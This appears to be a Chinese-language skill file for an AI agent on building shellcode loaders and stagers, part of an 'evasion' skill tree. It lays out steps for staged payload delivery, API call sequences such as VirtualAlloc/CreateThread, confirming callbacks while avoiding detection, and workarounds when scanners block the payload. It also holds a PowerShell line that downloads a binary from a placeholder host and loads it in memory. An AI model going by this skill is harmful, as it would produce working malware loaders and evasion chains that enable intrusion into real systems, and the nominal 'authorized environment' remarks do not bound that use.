---
name: rift-loader
description: Loader 与 Stager：shellcode 加载方式、分阶段投递、执行链构造。「loader」「shellcode」「stager」这类输入出现时。
metadata:
  author: wzzbl
  parent: rift-evasion
  tags: [rift, leaf, rift-evasion]
  keys: ["loader", "shellcode", "stager", "加载器", "注入", "donut", "pe2sh"]
---

# rift-loader · Loader 与 Stager

shellcode 加载方式、分阶段投递、执行链构造。

**父技能**：`rift-evasion`　｜　**关键词**：loader、shellcode、stager、加载器、注入、donut、pe2sh

## 作业四步

1. **定位** —— 先定投递形态：单文件/分阶段、脚本/PE/文档、落地/无落地。
2. **最小动作** —— 按执行点选 API：VirtualAlloc/CreateThread、回调、纤维、映射；给完整调用序列。
3. **判定** —— 交可编译 loader + 分阶段服务端配置 + 执行后的可见痕迹。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 加载方式 | 特点 | 检测面 |
| --- | --- | --- |
| 本地 shellcode | 简单，落盘风险 | 文件/内存 |
| 分阶段拉取 | 主文件干净 | 网络/内存 |
| PE → shellcode | 免落盘 | 内存映射 |
| 反射 DLL | 无文件模块 | 内存模块 |
| 白利用宿主 | 用系统二进制 | 进程链 |

## 最小可执行串

```text
1. 生成载荷（msfvenom/donut 等，授权环境）
2. 选加载器：本地/远程/PE 转换
3. 执行前记录：进程链、命令行、内存属性
4. 执行后验证：回连成功，且检测面未被命中
```

```powershell
# 远程拉取 + 内存执行（示意，授权环境）
$b = (New-Object Net.WebClient).DownloadData('http://OAST_DOMAIN/p.bin')
[Reflection.Assembly]::Load($b)
```

## 判据

- `hit`：载荷执行并回连，加载器本身不落盘或落地可清理
- 记录：加载方式、内存权限、模块列表、网络行为
- 只回连一次不算稳定；跑三次

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 被静态拦 | 转 `rift-lolbas` 静态面 |
| 内存扫描命中 | 加密/分段/改内存属性 |
| 回连失败 | 检查出口/代理/协议 |
| 宿主被拦 | 换宿主或分阶段 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `PAYLOAD` | 载荷 |
| `SAMPLE` | 样本路径 |
| `PROCESS` | 进程名 |
| `C2_HOST` | C2 主机 |

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
